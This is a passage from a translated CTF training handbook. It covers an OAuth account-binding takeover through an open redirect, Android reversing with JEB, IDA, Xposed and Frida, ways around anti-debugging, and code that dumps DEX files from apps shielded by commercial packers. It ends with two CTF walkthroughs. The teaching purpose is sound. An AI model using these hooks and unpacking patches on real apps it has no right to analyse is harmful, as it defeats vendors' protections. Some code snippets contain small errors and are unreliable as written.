在将普通用户绑定到 OAuth 账户时，首先会返回一个 Token，然后页面携带该 Token 进行跳转，以完成 OAuth 账户与普通用户的绑定。携带 Token 进行账户绑定的链接形式为`http://oauth.demo.com/main/oauth/?state=******`。访问该链接后，OAuth 账户将自动绑定到一个普通账户。

关键在于，普通用户可以通过访问带有 Token 的链接来完成普通账户和 OAuth 账户的绑定。同样，管理员也可以访问该链接来完成账户绑定。任意地址跳转漏洞可用于在远程服务器上部署一个跳转页面。跳转地址就是带有 Token 的绑定链接。当管理员访问提交的链接时，首先会被重定向到远程服务器，然后被重定向到绑定页面，以完成 OAuth 账户与管理员账户之间的绑定。此时，使用 OAuth 账户即可快速登录管理员账户。

### 3.4.3 逻辑缺陷总结

与前面提到的各种 Web 漏洞相比，逻辑漏洞的呈现没有固定格式。要利用逻辑漏洞，参与者需要对业务流程有很好的理解。在真实环境中挖掘逻辑漏洞还需要考虑多种认证方式和不同的业务线，此处不作讨论，读者可以在日常工作和生活中寻找乐趣。

## 3.5 总结

总的来说，在 CTF 竞赛的所有方向中，Web 挑战是最容易入门的。本书将 Web 题目涉及的主要漏洞分为三个层次：“入门”、“进阶”和“拓展”，每个层次各有一章，让读者循序渐进。然而，由于 Web 漏洞的分类非常复杂且繁多，技术更新速度也快于其他类型的题目，希望读者在阅读本书的同时补充相关知识，以便相互学习，提升自身能力。

关于本书的相关内容，读者可以在 N1BOOK（`https://book-en.nu1l.com/`）平台上找到相应的配套示例进行练习，从而更好地理解本书内容。

© 作者，经 Springer Nature Singapore Pte Ltd.独家许可，2022
Nu1L Team
CTFer 手册
[`doi.org/10.1007/978-981-19-0336-6_4`](https://doi.org/10.1007/978-981-19-0336-6_4)

# 4. APK

Nu1L Team^(1 )(1)Nu1L Team，中国上海

在 CTF 中，Android 挑战的数量通常较少，它们通常属于杂项（Misc）和逆向（Reverse）类别。前者通常试图根据系统特性隐藏数据，以测试参与者对 Android 的理解。后者主要考察选手对 Java 或 C/C++代码进行逆向的能力。挑战设计者通常会应用混淆（ollvm 等）、加固、反调试等技术来增加逆向应用程序的难度。这些挑战通常要求参与者熟悉常见的调试和逆向工具，并了解常见的反调试和脱壳方法。

本章将介绍一些 Android 开发的基础知识、解决 Android 系统上 CTF 挑战所需的必要技能、工具使用技巧，以及一些实用技能，如绕过反调试技术和脱壳。最后，我们试图通过分析几个示例，让读者更快、更好地入门 CTF APK 挑战。



## 4.1 Android 开发基础

### 4.1.1 Android 四大组件

一个 Android 应用程序由以下四个核心组件构成。

*   `Activity`：面向用户的应用组件或用于用户操作的视觉界面，基于 `Activity` 基类，并由 `ActivityManager` 管理。`ActivityManager` 还负责处理应用内部或应用之间发送的 `Intent` 消息。

*   `Broadcast Receiver`：接收和过滤广播消息的组件。应用需要在 `Manifest` 文件中注册一个接收器，使用 `Intent` 过滤器来过滤特定类型的广播消息，以便能够显式地接收广播消息，参见图 4.1。也可以在运行时通过 `registerReceiver` 动态注册。

*   `Service`：通常用于处理后台耗时逻辑。用户不直接与 `Service` 对应的应用进程交互。与其他 Android 应用组件一样，`Service` 也可以通过 IPC 机制接收和发送 `Intent`。

    要使用 `Service`，必须在 `Manifest` 清单文件中进行注册，参见图 4.2。

*   `Content Provider`：用于应用间数据共享的组件。例如，`ContactsProvider` 以集中方式管理联系人信息，其他应用（在请求权限后）可以访问这些信息。应用可以创建自己的 `Content Provider`，并将自己的数据暴露给其他应用。

![](img/506531_1_En_4_Fig1_HTML.png)

图 4.1

动态注册

![](img/506531_1_En_4_Fig2_HTML.png)

图 4.2

Service 注册

### 4.1.2 APK 文件结构

APK（Android 应用程序包）文件通常包含以下文件和目录。

1.  `meta-inf` 目录

`meta-inf` 目录包含以下文件。

*   `manifest.mf`：清单文件。

*   `cert.rsa`：应用签名文件。

*   `cert.sf`：资源列表及其对应的 SHA-1 签名。

2.  `lib` 目录

`lib` 目录包含与平台相关的库文件，可能包括以下文件。

*   `armeabi`：所有与 ARM 处理器相关的文件。

*   `armeabi-v7a`：与 ARMv7 及以上版本相关的文件。

*   `arm64-v8a`：适用于所有 ARMv8 处理器的 arm64 相关文件。

*   `x86`：所有与 x86 处理器相关的文件。

*   `x86_64`：所有与 x86_64 处理器相关的文件。

*   `mips`：与 MIPS 处理器相关的文件。

3.  `res`

`res` 存储未编译到 `resources.arsc` 中的其他资源。

4.  `assets`

`assets` 文件是可以通过 `AssetManager` 访问的资源文件。

5.  `AndroidManifest.xml`

`AndroidManifest.xml` 是 Android 组件清单文件，包含应用名称、版本、权限等信息。它以二进制 XML 文件格式存储在 APK 文件中，可以通过 `apktool`、`AXMLPrinter2` 等工具转换为纯文本 XML 文件格式。

6.  `classes.dex`

`classes.dex` 是 Android 运行时可执行文件。

7.  `resources.arsc`

`resources.arsc` 包含已编译的资源部分。

### 4.1.3 DEX 文件格式

DEX 是 Dalvik 可执行文件的缩写，是 Android Dalvik 可执行文件，DEX 文件包含可执行文件的所有 Java 层代码。当 DEX 被压缩和优化时，它不仅减小了程序的大小，还加快了查找类和方法的效率。DEX 文件的结构如图 4.3 所示。

![](img/506531_1_En_4_Fig3_HTML.png)

图 4.3

DEX 文件结构

DEX 文件的头部部分包含文件大小、校验和值、各数据类型表的偏移量和大小等数据。类型表包含以下类型。

*   `string table`：每个表项指向一个字符串数据偏移量。字符串数据由两部分组成，首先是通过 `uleb128` 编码的字符串变长长度，然后是具体的字符串数据，最后以‘\0’结尾。

*   `type table`：存储每个类型在字符串表中的索引。

*   `proto table`：每个条目包含三个元素，即函数原型缩写、返回类型索引和参数偏移量。参数偏移量的第一个元素是 `uint` 类型，表示参数的数量。

*   `field table`：每个表项描述一个变量，包含三个元素：变量所属的类、变量所属的类型以及变量的名称。

*   `method table`：每个表项描述一个函数，包含三个元素：函数所属的类、函数原型以及函数的名称。

*   `class table`：每个表项描述一个类，包含八个元素：类名、访问标志、父类偏移量、接口偏移量、源文件索引、类注释、类数据偏移量和静态变量偏移量。

*   `maps table`：保存上述每个表的大小和起始偏移量，系统可以从此表中快速定位每个表。

### 4.1.4 Android API

截至 2019 年 5 月，Android 的最新 API 级别是 28，对应的版本是 Pie。每个主要版本的 API 都有重大变化。在 `AndroidManifest.xml` 文件中，我们可以看到应用支持的最低 API 版本和用于编译的 API 版本。官方 Android API 列表如图 4.4 所示。

![](img/506531_1_En_4_Fig4_HTML.png)

图 4.4

官方 Android API 列表

### 4.1.5 Android 示例代码

Android 的编程语言是 Java，但截至 2017 年 5 月的 Google I/O 大会，官方 Android 语言已更改为 Kotlin（一种基于 JVM 的编程语言），它弥补了 Java 缺失的现代语言特性，并简化了代码，使开发者能够编写尽可能少的代码。本章仍以原始 Java 代码为例，展示 Android 应用程序的基本代码结构。

Android 应用程序的入口点是 `onCreate` 函数。

```java
public class MainActivity extends ActionBarActivity {
    /** Called when the activity is first created. */
    @Override
    public void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);
        Log.i("CTF", "Hello world Android!");
    }
}
```

`AndoridManifest.xml` 文件包含应用程序的入口、权限和可接受的参数。

```xml
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android"
    package="com.ctf.test">
    <uses-permission android:name="android.permission.WRITE_EXTERNAL_STORAGE"/>
    <uses-permission android:name="android.permission.READ_EXTERNAL_STORAGE"/>
    <application
        android:allowBackup="true"
        android:icon="@mipmap/ic_launcher"
        android:label="@string/app_name"
        android:supportsRtl="true"
        android:theme="@style/AppTheme">
        <activity android:name=".MainActivity">
            <intent-filter>
                <action android:name="android.intent.action.MAIN" />
                <category android:name="android.intent.category.LAUNCHER" />
            </intent-filter>
        </activity>
    </application>
</manifest>
```

## 4.2 APK 逆向工具

本节介绍 APK 逆向中使用的一些主要逆向工具和模块。好的工具可以大大加快逆向过程。Android 平台有大量的逆向工具，例如 `Apktool`、`JEB`、`IDA`、`AndroidKiller`、`Dex2Jar`、`JD-GUI`、`smali`、`baksmali`、`jadx` 等。本节主要讨论 `JEB`、`IDA`、`Xposed` 和 `Frida`。

### 4.2.1 JEB



Android 平台有许多反编译器，其中 JEB 是最强大的一款。JEB 从早期的 Android APK 反编译器发展而来，现在不仅支持 Android APK 文件反编译，还支持 MIPS、ARM、ARM64、x86、x86-64、WebAssembly、EVM 等多种架构。其用户界面和开放接口易于使用，极大地降低了逆向工程的难度，参见图 4.5。![](img/506531_1_En_4_Fig5_HTML.png)

图 4.5

JEB 反编译 APK

JEB 2.0 支持动态调试，易于使用，易于上手，可以调试任何开启了调试模式的 APK。

尝试附加时，如果进程标记为 D，表示该进程可以调试。否则，表示调试标志已关闭，该进程无法调试，参见图 4.6。![](img/506531_1_En_4_Fig6_HTML.png)

图 4.6

JEB 调试 APK

调试时，在 OSX 系统上，我们可以通过`Command+B`在 smali 层级设置断点。我们可以在右侧的`VM/Locals`窗口中检查当前位置每个寄存器的值。双击可以修改任何寄存器的值，参见图 4.7。![](img/506531_1_En_4_Fig7_HTML.png)

图 4.7

使用 JEB 修改任何寄存器的值

当处理一个关闭了调试功能的应用程序，或者处理一个非 Eng 版本的已 root Android 设备时，我们可能无法调试该应用程序。我们可以尝试通过 hook 系统接口来强制开启调试模式。以下代码用于在 Xposed Hook 的帮助下，动态修改非 Eng 手机的调试状态。

```java
Class pms=SharedObject.masterClassLoader.loadClass("com.android.server.pm.PackageManagerService");
XposedBridge.hookAllMethods(pms,"getPackageInfo",new XC_MethodHook() {
    protected void afterHookedMethod(MethodHookParam param) throws Throwable {
        int x = 32768;
        Object v2 = param.getResult();
        if(v2 != null) {
            ApplicationInfo applicationInfo = ((PackageInfo)v2).applicationInfo;
            int flag = applicationInfo.flags;
            if((flag&x) == 0) {
                flag |= x;
            }
            if((flag&2) == 0) {
                flag |= 2;
            }
            applicationInfo.flags = flag;
            param.setResult(v2);
        }
    }
});
```

在`PackageManagerService`的`getPackageInfo`函数中强制将应用调试标志设置为调试状态，将强制开启调试模式，使我们能够在任何已 root 的设备上完成动态调试。

### 4.2.2 IDA

在逆向工程原生库时，IDA 比 JEB 等其他逆向工具更胜一筹，其动态调试功能可以大大加速 Android Native 层的逆向工程速度。本节主要讨论如何使用 IDA 分析 Android 原生库（`.so`文件）。

进行 Android 原生层调试需要使用 IDA 自带的工具`android_server`：对于 32 位 Android 手机，使用 32 位`android_server`和 32 位 IDA；对于 64 位 Android 手机，使用 64 位`android_server`和 64 位 IDA。如果需要修改权限，参见图 4.8。![](img/506531_1_En_4_Fig8_HTML.png)

图 4.8

IDA 使用 `android_server` 调试 Android 原生库

IDA 的调试服务器默认监听端口`23946`，你需要使用`adb forward`命令将 Android 端口命令转发到本地机器。

```
adb forward tcp:23946 tcp:23946
```

打开 IDA Remote ARM/Android Debugger，参见图 4.9。![](img/506531_1_En_4_Fig9_HTML.png)

图 4.9

IDA 调试界面

对于 Hostname，选择默认的`127.0.0.1`或本地 IP 地址。对于 Port，选择默认的`23946`，参见图 4.10。![](img/506531_1_En_4_Fig10_HTML.png)

图 4.10

IDA 调试界面

然后选择要调试的应用程序，参见图 4.11。![](img/506531_1_En_4_Fig11_HTML.png)

图 4.11

选择要调试的应用程序

进入 IDA 主页面，选择模块，找到与该进程对应的原生层`.so`文件，参见图 4.12。![](img/506531_1_En_4_Fig12_HTML.png)

图 4.12

选择 `.so` 文件

双击打开`.so`的导出表，找到你想要调试的原生函数（参见图 4.13），然后双击进入函数页面，我们就可以设置断点并检查寄存器变化（参见图 4.14）。![](img/506531_1_En_4_Fig13_HTML.png)

图 4.13

找到你想要调试的原生函数

![](img/506531_1_En_4_Fig14_HTML.png)

图 4.14

检查寄存器变化

一些原生函数（`JNI_OnLoad`、`init_array`）在`.so`加载时默认会自动执行。这些函数无法使用上述方法直接调试，你需要在动态库加载之前中断。由于所有动态库都是由链接器加载的，我们需要定位链接器加载库的位置，然后在链接器初始化`.so`之前设置断点。

### 4.2.3 Xposed Hook

Xposed 是一个用于已 root 设备的 Android Hook 框架，它允许你在不修改应用程序源代码的情况下修改其运行状态。它通过用 Xposed 自己的`zygote`替换手机的孵化器`zygote`来工作，后者在启动时加载`XposedBridge.jar`。Xposed Hook 的步骤如下。

*   <1> 在`AndroidManifest.xml`的 application 标签中添加 Xposed 相关的 meta-data。

```xml
<meta-data android:name="xposedmodule" android:value="true" />
<meta-data android:name="xposeddescription" android:value="xposed description goes here" />
<meta-data android:name="xposedminversion" android:value="54" />
```

其中`xposedmodule`表示这是一个 Xposed 模块，`xposeddescription`描述模块的用途，可以引用`string.xml`中的字符串，`xposedminversion`是所需的 Xposed Framework 的最低版本。

*   <2> 导入`XposedBridgeApi` jar 包。在 Android studio 中修改`app/build.gradle`，添加以下内容：

```gradle
dependencies {
    ...
    provided files('lib/XposedBridgeApi-54.jar')
}
```

同步后，导入完成。

*   <3> 编写 Hook 代码。

```java
package com.test.ctf;

import de.robv.android.xposed.IXposedHookLoadPackage;
import de.robv.android.xposed.XposedBridge;
import de.robv.android.xposed.callbacks.XC_LoadPackage.LoadPackageParam;
import android.util.Log;

public class CTFDemo implements IXposedHookLoadPackage {
    public void handleLoadPackage(final LoadPackageParam lpparam) throws Throwable {
        XposedBridge.log("Loaded app: " + lpparam.packageName);
        Log.d("YOUR_TAG", "Loaded app: " + lpparam.packageName );
    }
}
```

*   <4> 声明 Xposed 入口。创建一个新的`assets`文件夹，并创建一个`xposed_init`文件，在其中填写 Xposed 模块入口类名，例如`com.test.ctf.CTFDemo`。

*   <5> 激活 Xposed 模块。在 Xposed 应用程序中激活该模块并重启以查看 Hook 的结果。

### 4.2.4 Frida Hook

Frida 是一个跨平台的 Hook 框架，支持 iOS 和 Android。对于 Android 应用程序，Frida 不仅可以 hook Java 层函数，还可以 hook 原生函数，这可以大大提高逆向分析的速度。安装 Frida 请参阅官方文档了解详情。接下来，我们将讨论一些使用 Frida 的技巧。

*   (1) Hook Android 原生函数。

```javascript
Interceptor.attach(Module.findExportByName("libc.so" , "open"), {
    onEnter: function(args) {
        send("open("+Memory.readCString(args[0])+","+args[1]+")");
    },
    onLeave:function(retval){}
});
```

*   (2) Hook Android Java 函数。




Java.perform(function () {var logtool = Java.use("com.tencent.mm.sdk.platformtools.y");logtool.i.overload('java.lang.String', 'java.lang.String', '[Ljava.lang.Object;'].implementation = function(a, b, c){console.log("hook log-->"+a+b);};});

*   (3) 从 `__fields__` 获取类成员变量。

```
console.log(Activity.$classWrapper.__fields__.map(function(field) {return Java.cast(field, Field)}));
```

*   (4) 在 Native 层获取 Android JNI 环境。

```
var env = Java.vm.getEnv();var arr = env.getByteArrayElements(args[2],0);var len = env.getArrayLength(args[2]);
```

*   (5) 获取 Java 层类的字段。

```
var build = Java.use("android.os.Build");console.log(tag + build.PRODUCT.value);
```

*   (6) 获取特定的 native 地址。

```
var fctToHookPtr = Module.findBaseAddress("libnative-lib.so").add(0x5A8);var fungetInt = new NativeFunction(fctToHookPtr.or(1), 'int', ['int']);console.log("invoke 99 > " + fungetInt(99) );
```

*   (7) 获取应用上下文。

```
var currentApplication = Dalvik.use("android.app.ActivityThread").currentApplication();var context = currentApplication.getApplicationContext();
```

Frida 需要在 root 环境中使用，但它也提供了一种无需 root 环境的代码注入方式：通过反编译，将代码注入到应用程序中，使其在初始化时加载与 Frida Gadget 相关的 so 文件，并将配置文件 `libgadget.config.so` 存储在 lib 目录中，以指示动态注入的 JS 代码的路径。重新打包应用程序后，你就可以在不 root 设备的情况下使用 Frida Hook。

## 4.3 APK 反调试

为了保护应用程序，开发者常常会通过各种方式增加逆向分析其核心逻辑的难度。调试技术是逆向工程师理解这些核心逻辑的重要手段。因此，相应的反调试技术就成了开发者的“盔甲”。这些反调试技术大多源自 Windows 平台，可分为以下几类。

1.  检测调试器特征。

    *   检查调试器端口，例如 IDA 调试默认使用的端口 23946。

    *   检测常见的调试器进程名，例如 `android_server`、`gdbserver` 等。

    *   检查 `/proc/pid/status` 或 `/proc/pid/task/pid/status` 中的 `Tracepid` 是否为 0。

    *   检测 `/proc/pid/stat` 或 `/proc/pid/task/pid/stat` 的第二个字段是否为 ‘t’。

    *   检查 `/proc/pid/wchan` 或 `/proc/pid/task/pid/wchan` 是否为 `ptrace_stop`。

2.  检测进程自身状态。

    *   检查父进程是否为 `zygote`。

    *   使用函数 `android.os.Debug.isDebuggerConnected` 进行检查。

    *   检测是否正在被 ptrace。

    *   检测代码中是否包含软件断点。

    *   触发异常并尝试捕获信号，如果信号无法被捕获，则可能存在调试器。

    *   检查某个代码段的运行时间是否超出预期。

攻击者绕过上述检测方法最简单的方式是定制 Android ROM，在 Android 系统层面隐藏调试器特征。例如，当使用 `ptrace` 函数检测进程是否被 ptrace 时，我们可以修改源代码，使 `ptrace` 函数始终返回非调试状态，从而绕过 ptrace 检测。系统的 API `isDebuggerConnected` 函数也可以通过修改源代码来绕过。简而言之，熟悉 Android 源代码并准备好定制固件，有助于加速逆向工程过程。

## 4.4 APK 脱壳

### 4.4.1 注入过程与内存转储

以下是在 Android 8.1 系统下，借助 Frida Hook，对受某种保护器保护的 APK 进行脱壳的代码片段。

http://androidxref.com/8.1.0_r33/xref/art/runtime/dex_file.cc#OpenCommon

```
----------------------------------------------------------------------------------------
Interceptor.attach(Module.findExportByName("libart.so", "_ZN3art15DexFileVerifier6VerifyEPKNS_7DexFileEPKhjPKcbPNSt3__112basic_stringIcNS8_11char_traitsIcEENS8_9allocatorIcEEEE"), {
    onEnter: function(args) {
        console.log("verify..")
        var begin = args[1]
        var dex_size = args[2]
        var file = new File("/data/data/com.xxx.xxx/"+dex_size+".dex","wb")
        console.log("dex size:"+dex_size.toInt32())
        file.write(Memory.readByteArray(begin,dex_size.toInt32()))
        file.flush()
        file.close()
    },
    onLeave:function(retval){
    }
});
```

这种方法背后的思路是，在 Dalvik/ART 模式下，如果 DEX 文件在某个时刻在内存中是顺序存储的，那么我们一定能找到一个特定的点，在该点 DEX 文件在内存中是完整的。使用 Hook，我们就能获取完整的原始 DEX 文件。如果没有反 Hook 代码，或者反 Hook 不够强，这是一种非常简单高效的脱壳目标的方法。

### 4.4.2 修改源码

通过修改 Android 源码来脱壳的思路与使用 Hook 类似，都是为了找到 DEX 文件在内存中完整存储的特定点。例如，可以修改 `dex2oat` 源码来摆脱某个厂商的壳。

`art/dex2oat/dex2oat.cc` Android8.x

```
make dex2oat// 编译和验证。
verification_results_->AddDexFile(dex_file);
std::string dex_name = dex_file->GetLocation();
LOG(INFO)<<"supersix dex file name:"<<dex_name;
if(dex_name.find("jiagu") != std::string::npos) {
    int len = dex_file->Size();
    char filename[256] = {0};
    sprintf(filename,"%s_%d.dex",dex_name.c_str(),len);
    int fd=open(filename,O_WRONLY|O_CREAT|O_TRUNC,S_IRWXU);
    if(fd>0) {
        if(write(fd, (char*)dex_file->Begin(), len) <= 0) {
            LOG(INFO)<<"supersix write fail.."<<filename;
        }
        LOG(INFO)<<"wirte successful"<<filename;
        close(fd);
    }else
        LOG(INFO)<<"supersix write fail2.."<<filename;
}
```

另一种修改源码脱壳的方法是修改 Android 8.1 中的以下文件。

`runtime/base/file_magic.cc`

`art/runtime/dex_file.cc`

```
////////////// art/runtime/base/file_magic.cc
#include <fstream>
#include <memory>
#include <sstream>
#include <unistd.h>
#include <sys/mman.h>

File OpenAndReadMagic(const char* filename, uint32_t* magic, std::string* error_msg) {
    CHECK(magic != nullptr);
    File fd(filename, O_RDONLY, /* check_usage */ false);
    if (fd.Fd() == -1) {
        *error_msg = StringPrintf("Unable to open '%s' : %s", filename, strerror(errno));
        return File();
    }
    /////////////////// 添加
    //struct stat st;
    // 让我们限制处理的文件列表
    if (strstr(filename, "/data/data") != NULL) {
        char* fn_out = new char[PATH_MAX];
        strcpy(fn_out, filename);
        strcat(fn_out, "__unpacked_dex");
        int fd_out = open(fn_out, O_WRONLY | O_CREAT | O_EXCL, S_IRUSR | S_IWUSR | S_IRGRP | S_IROTH);
        if (!fstat(fd.Fd(), &st)) {
            char* addr = (char*)mmap(NULL, st.st_size, PROT_READ, MAP_PRIVATE, fd.Fd(), 0);
            int ret = write(fd_out, addr, st.st_size);
            ret = 0; // 无用
            munmap(addr, st.st_size);
        }
        close(fd_out);
        delete []fn_out;
    }
    ////////////////////
    int n = TEMP_FAILURE_RETRY(read(fd.Fd(), magic, sizeof(*magic)));
```

```
////////////// art/runtime/dex_file.cc
DexFile::DexFile(const uint8_t* base,
                 size_t size,
                 const std::string& location,
                 uint32_t location_checksum,
                 const OatDexFile* oat_dex_file)
    …oat_dex_file_(oat_dex_file) {
    ////////////// 添加
    ////
    // 让我们限制处理的文件列表
    if (location.find("/data/data/") != std::string::npos) {
        std::ofstream dst(location + "__unpacked_oat", std::ios::binary);
        dst.write(reinterpret_cast<const char*>(base), size);
        dst.close();
    }
    ////结束
    //////////////
    CHECK(begin_ != nullptr) << GetLocation();
    //////////////////////////
```

### 4.4.3 类重载与 DEX 重构

对于某些壳，DEX 文件在内存中从未完整出现过。因此，我们无法使用上述技术进行脱壳。幸运的是，我们有 FUPK3 ([`​bbs.​pediy.​com/​thread-246117-1.​htm`](https://bbs.pediy.com/thread-246117-1.htm))，一个基于修改 Android 源码的 DEX 重构工具。




要使用 FUPK3，我们首先需要在编译 Android 源代码之前对其进行补丁。
```
cd dalvik
patch -p1 < dalvik_vm_patch.txt
cd framework/base
patch -p1 < framework_base_core_patch.txt
```
具体步骤如下。

*   <1> 在手机上打开 FUPK3，点击图标，选择要解包的应用，然后点击 UPK 进行解包。

*   <2> 当前的加壳信息会显示在 Logcat 中，过滤器为 `LOG TAG: F8LEFT`。

*   <3> 在信息界面中，成功脱壳的 DEX 文件显示为蓝色，否则显示为红色。

*   <4> 可能有些 DEX 文件无法一次性完全脱壳，因此需要多次点击 UPK。

*   <5> 转储的 DEX 文件位于 `/data/data/pkgname/.fupk3` 目录中。

*   <6> 点击 CPY，将脱壳后的 DEX 文件复制到临时目录 `/data/local/tmp/.fupk3`。

*   <7> 导出 DEX：`adb pull /data/local/tmp/.fupk3 localFolder`。

*   <8> 使用 FUnpackServer 重建 DEX 文件：`java -jar upkserver.jar localFolder`。

## 4.5 CTF 中的 APK

### 4.5.1 OLLVM 混淆的原生应用逆向 (NJCTF 2017)

NJCTF 2017 有一个完全用原生代码编写的原生应用，其 `AndroidManifest.xml` 内容如图 4.15 所示。
![](img/506531_1_En_4_Fig15_HTML.png)

图 4.15

`AndroidManifest.xml` 内容

可以看出，该应用只有一个主活动类：`android.app.NativeActivity`。使用 JEB 我们可以看到 Java 层没有实现任何内容，如图 4.16 所示。该应用包含一个库（so），该库使用了 OLLVM 来混淆其核心逻辑，如图 4.17 所示。
![](img/506531_1_En_4_Fig16_HTML.png)

图 4.16

JEB

![](img/506531_1_En_4_Fig17_HTML.png)

图 4.17

`liban-a.so`

深入研究该库的核心逻辑，我们可以看到程序从加速度计获取当前设备的 x、y、z 坐标。然后进行计算，仅当 x、y、z 满足特定条件时才输出 flag。由于该库被严重混淆，要找出满足的条件极其困难，因此我们可能需要考虑新的出路。

我们可以注意到一个名为 `flg` 的函数似乎非常可疑：
```c
char *__fastcall flg(int a1, char *a2)
```

此函数接受一个 int 值并计算生成的字符串（挑战描述指出 flag 仅由可打印字符组成）。因此，一个简单的解决方案是直接调用 `flg` 函数并运行穷举搜索，找到所有可打印 flag 的组合。

解题脚本如下。
```c
#include<stdio.h>
int j_j___modsi3(int a, int b) {
    return a%b;
}
int j_j___divsi3(int a, int b) {
    return a/b;
}
char flg(int a1, char *out) {
    char *v2; // r6@1
    int v3; // ST0C_4@1
    int v4; // r4@1
    int v5; // r0@1
    int v6; // ST08_4@1
    int v7; // r5@1
    int v8; // r0@1
    int v9; // r0@1
    char v10; // ST10_1@1
    int v11; // r0@1
    int v12; // r5@1
    int v13; // r0@1
    int v14; // ST18_4@1
    int v15; // r0@1
    int v16; // r0@1
    char v17; // r0@1
    char v18; // ST04_1@1
    int v19; // r0@1
    char v20; // r0@1
    int v21; // r1@1
    int v22; // r5@1
    int v23; // r0@1
    char v24; // r0@1
    v2 = out;
    v3 = a1;
    v4 = a1;
    v5 = j_j___modsi3(a1, 10);
    v6 = v5;
    v7 = 20 * v5;
    *v2 = 20 * v5;
    v8 = j_j___divsi3(v4, 100);
    v9 = j_j___modsi3(v8, 10);
    v10 = v9;
    v11 = 19 * v9 + v7;
    v2[1] = v11;
    v2[2] = v11 - 4;
    v12 = v4;
    v13 = j_j___divsi3(v4, 10);
    v14 = j_j___modsi3(v13, 10);
    v15 = j_j___divsi3(v4, 1000000);
    v2[3] = j_j___modsi3(v15, 10) + 11 * v14;
    v16 = j_j___divsi3(v4, 1000);
    v17 = j_j___modsi3(v16, 10);
    // LOBYTE(v4) = v17;
    v4 = v17;
    v18 = v17;
    v19 = j_j___divsi3(v12, 10000);
    v20 = j_j___modsi3(v19, 10);
    v2[4] = 20 * v4 + 60 - v20 - 60;
    v21 = -v6 - v14;
    v22 = -v21;
    v2[5] = -(char)v21 * v4;
    v2[6] = v14 * v4 * v20;
    v23 = j_j___divsi3(v3, 100000);
    v24 = j_j___modsi3(v23, 10);
    v2[7] = 20 * v24 - v10;
    v2[8] = 10 * v18 | 1;
    v2[9] = v22 * v24 - 1;
    v2[10] = v6 * v14 * v10 * v10 - 4;
    v2[11] = (v10 + v14) * v24 - 5;
    v2[12] = 0;
    return v2;
}
int main() {
    char out[256], flag = 0;
    for(unsigned int I = 0; I <= 4294967295-1; ++i) {
        flag = 0;
        memset(out, 0, 256);
        flg(i, out);
        if(strlen(out) >= 10) {
            for(int j=0; j<12; ++j) {
                if((out[j] >= 'a' && out[j] <= 'z') || (out[j] >= 'A' && out[j] <= 'Z') ||
                   (out[j] >= '0' && out[j] <= '9')|| out[j] == '_' )
                    continue;
                else {
                    flag = 1;
                    break;
                }
            }
            if(flag == 0)
                printf("%s\n", out);
        }
    }
    return 0;
}
```

我们可以看到，我们总是可以从不同的角度看待 CTF 挑战。有时我们可能会想出非预期的解决方案，绕过设计者设置的障碍。

### 4.5.2 反调试与反虚拟机 (XDCTF 2016)

在 XDCTF 2016 中有一个 Android 逆向工程挑战，它包含一些基本的反调试、反虚拟机技术。通过调试来分析程序总是更好的，因此我们最好先绕过其反机制。

要移除 Java 层上的反调试代码（如图 4.18 所示），我们应该删除反调试的 smali 代码，重新打包并重新签名应用。
![](img/506531_1_En_4_Fig18_HTML.png)

图 4.18

Java 层上的反调试代码

验证 flag 的关键函数位于原生层。正如我们在图 4.19 中看到的，这里也采用了一些反调试机制。程序测试当前的 `TracerPid` 以检测是否正在被 ptrace。像 IDA Pro 这样的调试器使用 ptrace 来调试程序。如果我们想绕过这个反机制，我们可以简单地修补这个函数，删除反代码。或者，我们可以修改 Android 源代码，将 `TracerPid` 永久设置为 0。
![](img/506531_1_En_4_Fig19_HTML.png)

图 4.19

验证 flag 的关键函数位于原生层

在我们消除了这些反机制之后，我们可以通过调试轻松地弄清楚，程序获取输入的第 5 到 38 个字节，将其反转，进行 base64 编码，然后将编码结果与以下内容进行比较：
`dHR0dGlldmFodG5vZGllc3VhY2VibGxlaHNhdG5hd2i`
因此，我们可以简单地 base64 解码这个字符串并将其反转回原始顺序，然后 flag 就出现了。
`iwantashellbecauseidonthaveitttt`

## 4.6 总结

从示例中可以看出，CTF 中的 APK 挑战通常测试参赛者的逆向工程技能以及他们对 Android 系统的理解。只有理解了防御机制，我们才能真正掌握破解它们的手段。

© 作者，经 Springer Nature Singapore Pte Ltd. 独家许可，2022
Nu1L Team
CTFer 手册
[`doi.org/10.1007/978-981-19-0336-6_5`](https://doi.org/10.1007/978-981-19-0336-6_5)

# 5. 逆向工程

Nu1L Team^(1  )(1)
Nu1L Team，中国上海

逆向工程是一个技术过程，涉及对目标产品进行逆向分析和研究，以推导出产品的处理流程、组织结构和功能规格等设计元素，从而生产出功能相似但不完全相同的产品。在 CTF 中，逆向工程通常指软件逆向工程，即分析编译后的可执行文件，研究程序行为和算法，并根据分析恢复 flag。

## 5.1 逆向工程基础

### 5.1.1 逆向工程概述

一般来说，CTF 中的逆向工程通常采用程序接收用户输入并在程序中执行一系列校验和算法的形式，这些算法可以是常用的加密算法，也可以是作者创建的算法。例如，一个游戏使用用户输入作为游戏的操作来判断 flag 是否正确。这类题目要求参赛者具备一定的算法、思维甚至联想能力。



本节将介绍开始 CTF 逆向挑战所需的基础知识，并介绍常用工具，假设你已具备一些 C 语言基础。本节还将介绍常用工具。

### 5.1.2 可执行文件

软件逆向工程分析的目标是程序，即一个或多个可执行文件。本节将简要介绍可执行文件的生成过程、常见的可执行文件类型，以便你对其有初步了解。

##### 1. 可执行文件的形成过程（编译与链接）

如果你是初学者，理解可执行文件至关重要。同样，如同人类文明的创造，可执行文件并非凭空直接产生，而是经历了一系列步骤。大多数可执行文件是用高级语言编译的。通常，它包含以下步骤。

*   <1> 用户将一组用高级语言编写的源代码交给编译器。

*   <2> 编译器解析输入，并为源代码生成汇编代码。

*   <3> 汇编器接收编译器生成的汇编代码，并将其汇编成机器码。然后将机器码临时存储在各个目标文件中。

*   <4> 现在已经生成了几个目标文件，但目标是生成单个可执行文件。这时需要链接器介入，将分散的目标文件相互连接成一个完整的程序。然后，用指定程序运行环境的各种参数填充可执行文件格式。最后，我们得到一个完整的可执行文件。

在实际环境中，我们必须考虑生成的可执行文件的大小、性能、信息保护等问题。在此过程中会丢失一些信息。例如，源代码中的注释通常在编译过程中被丢弃，汇编代码中的标签，以及函数名和类型名等符号信息在链接过程中也会被丢弃。逆向工程要求攻击者利用其知识和经验恢复部分丢失的信息，以实现攻击者的目标。

##### 2. 不同格式的可执行文件

